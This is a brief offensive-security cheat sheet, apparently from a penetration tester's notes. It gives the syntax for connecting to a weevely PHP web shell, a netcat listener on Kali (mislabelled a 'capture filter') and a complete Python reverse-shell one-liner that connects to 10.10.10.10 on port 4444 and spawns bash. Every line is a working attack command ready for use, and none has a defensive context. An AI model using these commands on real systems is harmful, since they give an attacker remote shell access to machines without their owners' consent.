Weevely Syntax:

`weevely http://[ip/hostname]/[directory]/[filename.php] password1`

Create a capture filter on kali:

`nc -nlv -p 4449`

Python reverse shell:

`python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.10.10",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'`

